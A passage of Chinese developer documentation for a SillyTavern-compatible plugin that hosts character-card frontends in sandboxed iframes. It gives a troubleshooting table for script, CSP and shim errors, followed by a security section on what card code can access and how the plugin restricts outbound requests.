| 控制台报 `Uncaught (in promise) Error: unknown command: /sys` | 卡的脚本用酒馆内置 `/sys` 写系统提示；旧构建的 STscript 只有变量/发送/裁剪，`/sys` 落到未知命令 | 更新构建：`/sys` 插入一条系统楼层（`role: 'system'`、`extra.type = 'system'`）并返回空输出；需要模型可见的内容仍走 `/send` 或卡内生成 |
| 控制台报 `expected a slash command, got: …`，内容其实是消息正文 | 卡的 `/sys` / `/send` 参数跨多行；旧解释器把每个换行都当成脚本边界，第二行起被当成新命令 | 更新构建：换行只在下一行以 `/` 开头时开启新命令，多行正文留在同一参数里（见 §6） |
| 卡前端里的 `iframe` / `srcdoc` 画面空白 | 嵌套 `srcdoc` 本身不受 `frame-src 'none'` 拦截；常见原因是父 facade 缺少 `Function`、`document.createElement` 或浏览器全局 | 先用 iframe console 确认初始化错误；更新构建中的 facade 兜底 |
| 「美化前端」显示空白画布，但「自动运行中（N 个卡脚本）」 | 当前聊天没有完整 HTML 楼层；自动运行的卡脚本只是浮层，不是主界面。很多卡的开局界面由**正则**生成（例如「开局正则」匹配首楼并替换成完整 HTML），该正则被 `disabled: true` 跳过 | 在「正则脚本」分区「从角色卡同步」，启用匹配首楼的 HTML 正则（必要时同步启用状态栏正则），回「美化前端」点刷新；首楼已保存时重渲染即可，必要时新建聊天/重生成首楼 |
| 状态栏一直空 | 模型没有输出 `<UpdateVariable>`，或卡内状态栏正则被禁用 | 用提示词查看器看实发请求；确认正则未 disabled；首轮检查 `initialized_lorebooks` 是否已播种 |
| 表单/快速选项点了没反应 | 宿主页找不到可见 composer，或输入框被面板遮挡 | 看 iframe console 的 `no visible host composer textarea found`；先把输入框滚动到可视区 |
| 卡里的按钮点了没反应 | 按钮是 `disabled` / `aria-disabled="true"`（例如行动台的「必杀」在净化之力 <100 时），浏览器不派发 click；或 MVU 写入失败被卡自己吞掉 | 宿主不再为 disabled 控件额外弹提示（以卡自己的禁用态为准）；变量写入失败仍会弹「变量写入失败: …」toast |
| 世界书写入后生成/状态栏没变化 | 副本按聊天隔离，且生成读取的是**副本**；基础 `worlds/` 面板不会显示副本内容 | 用 `getWorldbook(name)` 读回确认副本；需要回到原版就点「重置会话世界书」 |
| 刷新后 GM 面板的 Zod 改动不见了 | 改动只在会话脚本树副本里；写入失败时 `updateScriptTreesWith` 会拒绝而不是假装成功 | 看卡脚本 tab 列表是否显示改后的名称/字符数；确认 `scripts.put` 没报错。切到别的聊天本来就读不到本聊天的副本 |
| 重置卡脚本后 GM 面板还是旧内容 | 重置会删除副本并停止正在运行的脚本，但已经打开的 GM 面板不会自我改写 | 重新点「运行」；列表此时应回到角色卡原版 |
| GM 悬浮面板挂载时报 `appendChild of null` | 卡脚本未运行，或运行的是旧构建（`fakeDocument.body` 为 null） | 开启 `cardScriptsAutoRun` 让 AgentTavern 在「美化前端」里自动运行；关闭设置时可在右栏「卡脚本」手动运行 GM 面板；确认构建包含 document facade |
| 启动诊断报 `TypeError: t[e(...)] is not a function` | 卡调用了 `getLoadedPresetName` / `getPreset` / `getCharData` 等旧构建缺失的 JSR 函数 | 更新到包含 §2.4 / §4 新兼容面的构建；本插件现在提供这些函数 |
| 资源包下载完成却报「资源包已损坏」 | 资源包密钥由卡的 `creator` / `character_version` / `creator_notes` 派生；`getCharData('current').data` 必须是 V2 原始字段（snake_case），宿主内部的 IR（`characterVersion` / `creatorNotes`）不能直接暴露给卡 | 更新构建并让 iframe 重新渲染；仍失败时检查下载是否被代理/断流截断 |
| 资源包首次加载时控制台报 `frontend/idb/get` 404 | 虚拟 IndexedDB 的缓存未命中被当作错误返回；原生 `get()` 未命中应是 `onsuccess(undefined)`，部分卡把任何 IndexedDB 失败都当成缓存损坏 | 更新构建：未命中返回 204，shim 以成功结果回填 `undefined` |
| 结构化生成报 `returned no text (finish_reason=tool_calls)` | 供应商把结果放进 `message.tool_calls`，`content` 为 null；旧桥只读 content | 更新构建：`generate` 代理在 content 为空时返回 `tool_calls[].function.arguments` / 旧式 `function_call.arguments` 的文本 |
| 卡报 `Connecting to 'blob:null/…' violates ... connect-src https:` / `Fetch API cannot load blob:` | 资源包或 WASM 加载器把本地数据包成 blob URL 再 `fetch`；旧 CSP 只放行 `https:` | 更新构建：开启「允许美化前端加载外部资源」后 `connect-src` 为 `https: blob:`；blob 不增加外网可达面 |
| 控制台反复出现 `[Violation] Permissions policy violation: unload is not allowed in this document` | Chromium 默认禁止跨源 iframe 注册 `unload`；沙箱 `srcdoc` 没有响应头，`allow="unload"` 也无法把它打开 | 宿主注入垫片，把 iframe 内 `window` / `document` 的 `unload` 监听转成 `pagehide`；卡代码无需改 |
| 面板脚本报 `... Tavern bootstrap failed ... SillyTavern slash-command API is unavailable` | 这类脚本启动时用 `SillyTavern.SlashCommand.fromProps` + `SlashCommandParser.addCommandObject` 注册自己的命令；旧 shim 没有这两个对象 | 更新构建：iframe 提供本地注册面，`triggerSlash('/<name>')` 在 iframe 内执行回调（§6） |
| 同一类脚本接着报 `Accessible SillyTavern parent window was not found` | 它会沿 `window.parent` 找带 `#chat` 的祖先窗口，并要 `getOneCharacter` / ST HTTP 端点；沙箱只有本 iframe 文档 | 🧱 结构性限制，不是 shim 缺口：完整支持需要定义角色/设置读取与会话写入边界，属于独立提案；详见交付说明 |
| `Invalid or unexpected token` 出现在插件 client bundle | 加载了包含模板字面量注释的旧/中间构建 | 重新构建并重启 DSH；`client/index.js` 必须通过 `node --check` |
| 字体报 `font-src ... blocked` | 旧 CSP 只允许 `data: https:`，卡用 blob URL 字体 | 更新构建：`font-src data: blob: https:` |

---

## 9. 安全提醒（给你的，也是给玩家的）

- 你的前端**读不到**宿主的 Cookie、localStorage、其它聊天、API Key；
- 你的前端**改不了**角色卡、基础世界书资产、脚本、设置；
- 你的前端**能改**当前聊天的正文、楼层变量、聊天变量、global 变量、角色作用域覆盖层，以及当前
  聊天的**会话世界书副本**——这些都是真实数据，写之前先读、先确认，别在
  `setInterval` 里无脑覆盖。角色覆盖层只落 `state.json` 的 `characterVariables`，角色卡文件本身仍是只读；副本可以随时用「重置会话世界书」丢弃，角色覆盖层删除对应角色键即可重置。
- 你的前端 `localStorage` 会按角色写回 `state.json` 的 `frontendStorage`
  （上限 512KB/角色）；`sessionStorage` 只在 iframe 内。
- `TavernHelper.generate` 的 `custom_api.key` 只随单次 RPC 进入宿主 Node 进程，
  用于 outbound `Authorization`；不写 snapshot/state.json/日志，错误消息会 redact。
  只对信任的卡配置 API 源。
- `TavernHelper.generate` 默认只允许公网 `https://` 主机；loopback 需部署方设置
  `DSH_SOULMOJITO_FRONTEND_LOOPBACK_ORIGIN` 显式声明一个精确 origin，卡无法自行开启，
  也到不了其它本地端口。私有网段、link-local、unique-local、云元数据地址会被结构化
  拒绝（`TAVERN_FRONTEND_TARGET_BLOCKED`），不会改连其它端点。策略只检查 URL 字面，
  不做 DNS 解析，因此公网域名重绑定到内网仍是残余风险；不要把 loopback 代理或内网
  服务暴露到公网。
- `replaceVariables` 是**整表替换**：忘了展开旧值就等于把所有变量清空。
  不确定时用 `insertOrAssignVariables` 或 `updateVariablesWith`。
